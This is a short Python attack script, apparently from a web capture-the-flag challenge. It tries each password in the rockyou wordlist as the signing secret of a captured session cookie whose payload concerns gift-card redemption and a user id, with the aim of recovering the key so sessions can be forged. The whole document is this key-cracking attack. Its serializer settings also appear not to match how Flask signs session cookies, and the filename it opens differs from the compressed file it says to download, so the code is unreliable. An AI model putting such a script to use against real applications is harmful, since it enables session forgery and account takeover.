import itsdangerous, sys

cookie = 'eyJfZmxhc2hlcyI6W3siIHQiOlsiZXJyb3IiLCJZb3UndmUgYWxyZWFkeSByZWRlZW1lZCB0aGF0IGdpZnQgY2FyZC4iXX1dLCJ1aWQiOjV9.aj2qTQ.ej2VmC95F4qL1NHkY9UrSFSs4tg'

# Download rockyou nếu chưa có:
# wget https://github.com/praetorian-inc/Hob0Rules/raw/master/wordlists/rockyou.txt.gz

import gzip, os
wl = 'rockyou.txt'
opener = gzip.open if wl.endswith('.gz') else open
signer = itsdangerous.URLSafeTimedSerializer
with opener(wl, 'rb') as f:
    for i, line in enumerate(f):
        key = line.strip().decode('utf-8', errors='ignore')
        try:
            signer(key).loads(cookie, max_age=999999999)
            print(f'FOUND SECRET KEY: {repr(key)}')
            sys.exit(0)
        except: pass
        if i % 100000 == 0:
            print(f'  {i:,} tried...')
print('Not found')